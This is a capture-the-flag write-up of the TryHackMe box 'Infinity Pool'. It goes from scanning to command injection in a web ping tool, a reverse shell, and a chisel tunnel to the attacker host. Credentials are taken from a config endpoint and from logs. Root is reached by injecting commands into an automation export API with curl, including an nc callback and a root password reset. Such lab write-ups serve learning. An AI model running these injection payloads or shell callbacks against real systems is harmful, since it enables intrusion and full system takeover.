# Infinity Pool
![1](1.png)
![3](3.png)

This challange is start of `Act 3`.
![2](2.png)

While this challange is boot2root. Let's start with nmap.
## nmap
```sh
$nmap -p- -A -v 10.48.136.116
Starting Nmap 7.95 ( https://nmap.org ) at 2026-08-07 15:11 IST
Nmap scan report for 10.48.136.116
Host is up (0.035s latency).
Not shown: 65533 filtered tcp ports (no-response)
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.18 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 bc:8c:a6:52:fc:22:4a:73:76:e9:0b:7a:32:28:30:64 (ECDSA)
|_  256 f6:61:1a:24:4b:2f:10:da:f7:d1:1c:40:fe:fe:19:cd (ED25519)
80/tcp open  http    Gunicorn
| http-robots.txt: 2 disallowed entries 
|_/internal/ /status
|_http-server-header: gunicorn
| http-methods: 
|_  Supported Methods: GET HEAD OPTIONS
|_http-title: Byte Lotus &mdash; Stay Noticed
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

NSE: Script Post-scanning.
Initiating NSE at 15:14
Completed NSE at 15:14, 0.00s elapsed
Initiating NSE at 15:14
Completed NSE at 15:14, 0.00s elapsed
Initiating NSE at 15:14
Completed NSE at 15:14, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 144.08 seconds

```

## port - 80
![4](4.png)
And check source code and found `app.js`.
![5](5.png)

```sh
// Byte Lotus front-end bootstrap.
// TODO(ops): the staff connectivity tool at /status posts to the legacy
// /internal/netcheck handler. Keep it out of the public nav until the new
// auth gateway ships. Disallowed in robots.txt for now.
console.log("Stay Noticed\u2122");
```

### dirsearch
```sh

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: 1.png | HTTP method: GET | Threads: 25 | Wordlist size: 9481

Output File: /home/mayomacam/Documents/tryhackme/hackerholiday/day11-infinitypool/reports/http_10.48.136.116/_26-08-07_15-16-53.txt

Target: http://10.48.136.116/

[15:16:53] Starting: 
[15:17:30] 200 -   53B  - /robots.txt
[15:17:34] 200 -  936B  - /status?full=true
[15:17:34] 200 -  936B  - /status

Task Completed
```

and we got `robots.txt`
![6](6.png)

then start checking `/internals/`
![7](7.png)

And `/status`
![8](8.png)

### /status page
Based on description can know for sure, here we can check other ips, which is more in line with `ssrf`.
I checked with `127.0.0.1`,
![9](9.png)

So this is ping service, let's try `command injection`.
I tried to use commix but failed but when i just most basic, it worked.
![10](10.png)

## user - web
And got our reverse shell.
![11](11.png)

And got our flag.
![12](12.png)

Next, checking the system.
![13](13.png)

And we can't access those folders beside edge.
Found interesting things in process,
```
root         663  0.0  0.6  34276 24260 ?        Ss   09:40   0:00 /var/www/infinity_pool/automation/venv/bin/python3 /var/www/infinity_pool/automation/venv/bin/gunicorn --workers 1 --bind 127.0.0.1:9000 wsgi:app
web          664  0.0  0.6  34344 24188 ?        Ss   09:40   0:00 /var/www/infinity_pool/edge/venv/bin/python3 /var/www/infinity_pool/edge/venv/bin/gunicorn --workers 1 --bind 0.0.0.0:80 wsgi:app
svc-wat+     665  0.0  0.6  34276 24224 ?        Ss   09:40   0:00 /var/www/infinity_pool/watchtower/venv/bin/python3 /var/www/infinity_pool/watchtower/venv/bin/gunicorn --workers 1 --bind 127.0.0.1:3000 wsgi:app

```

We need to check port 9000 webapp.
So set reverse shell.
![14](14.png)

Then update the reverse connection with this
```sh
chisel client 192.168.169.31:8081 R:3000:127.0.0.1:3000 R:9000:127.0.0.1:9000 R:8088:127.0.0.1:8088 R:8089:127.0.0.1:8089 R:3306:127.0.0.1:3306 R:8010:127.0.0.1:8080
```

### watchtower app - port 3000
![15](15.png)

and `/api/health`
![16](16.png)

#### /api/config
![17](17.png)

```sh
{
  "automation_endpoint": "http://127.0.0.1:9000",
  "note": "internal network only -- do not expose",
  "ops_note": "UCP still on default template creds (FreePBXUCPTemplateCreator) -- ROTATE.",
  "telephony_pass": "St4yN0t1c3d_2026",
  "telephony_portal": "http://127.0.0.1:8080/ucp",
  "telephony_user": "FreePBXUCPTemplateCreator"
}
```

And we got creds.

### automation webapp - port 8080
![18](18.png)

And we got user control panel on `/ucp`.
![19](19.png)

And this is a default installation with default creds.
![20](20.png)

And found `/admin/config.php` page.
![21](21.png)

## root
I found asterikinfo version,
![22](22.png)
This is vulnerable version, while ucp `16.0.45` is fully patch version.
For abusing this ucp, search and found this post: https://github.com/FreePBX/security-reporting/security/advisories/GHSA-p42w-v77m-hfp8
With this post, first check for user, which exist.
```
_galera:x:115:65534::/nonexistent:/usr/sbin/nologin
mysql:x:116:123:MariaDB Server,,,:/nonexistent:/bin/false
asterisk:x:117:124:Asterisk PBX daemon,,,:/var/lib/asterisk:/usr/sbi
```

While user with `asterikinfo` group are `dialout and audio`, both are not normal users.
So we need to find more info, while search found mysql creds:
```sh
web@tryhackme-2404:/etc$ cat odbc.ini
[MySQL-asteriskcdrdb]
Description=MySQL connection to 'asteriskcdrdb' database
driver=MySQL
server=localhost
database=asteriskcdrdb
Port=3306
Socket=/var/lib/mysql/mysql.sock
option=3
Charset=utf8
```

And while searching for more info found logs,
![24](24.png)

And got new creds:
```
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'CWINUSEBUSY' to '1'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'AMPMGRUSER' to '1c7214a9a1ed5f3d63d67d6ab41e6a2a'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'AMPMGRPASS' to 'c8fcd12bacbfed7b02c80503f4fecde1'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'ASTMANAGERHOST' to 'localhost'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'AMPDBENGINE' to 'mysql'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'AMPDBHOST' to 'localhost'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'AMPDBNAME' to 'asterisk'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'AMPDBUSER' to 'freepbxuser'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'AMPDBPASS' to 'ece97a09f081c10582611155a1725d27'
[2026-06-30 10:02:25] VERBOSE[47940] pbx_variables.c: Setting global variable 'AMPBIN' to '/var/lib/asterisk/bin'
```

while also found a automation key `cc_auto_7b3f9a1c4e0d2f6a`,
![25](25.png)

With the key in hand, `/jobs/export` behaved like the earlier netcheck endpoint - the report field gets built into a shell command (`tar czf /var/automation/exports/<report>.tgz /var/automation/data ...`) without sanitization, and it runs as root. Breaking out with ; and closing the rest of the line with #:
```sh
$curl -s -X POST http://127.0.0.1:9000/jobs/export \
  -H "Authorization: Bearer cc_auto_7b3f9a1c4e0d2f6a" \
  -H "Content-Type: application/json" \
  -d '{"report":"x.tgz /var/automation/data; id #"}'
```
![26](26.png)

This confirmed that we cna run commands.
So next, let's get root.
```sh
curl -s -X POST http://127.0.0.1:9000/jobs/export \
  -H "Authorization: Bearer cc_auto_7b3f9a1c4e0d2f6a" \
  -H "Content-Type: application/json" \
  -d '{"report":"x.tgz /var/automation/data; nc 192.168.169.31 4445 #"}'
```
But shell failed, we can do, by downloading a reverseshell php in `/var/www/infinity_pool/automation`. But let's just change root passwd.
```sh
curl -s -X POST http://127.0.0.1:9000/jobs/export \
  -H "Authorization: Bearer cc_auto_7b3f9a1c4e0d2f6a" \
  -H "Content-Type: application/json" \
  -d '{"report":"x.tgz /var/automation/data; echo 'root:newpassword' | sudo chpasswd #"}'
```
![27](27.png)

And got root.



THM{tr4c3d_t0_th3_h0r1z0n}

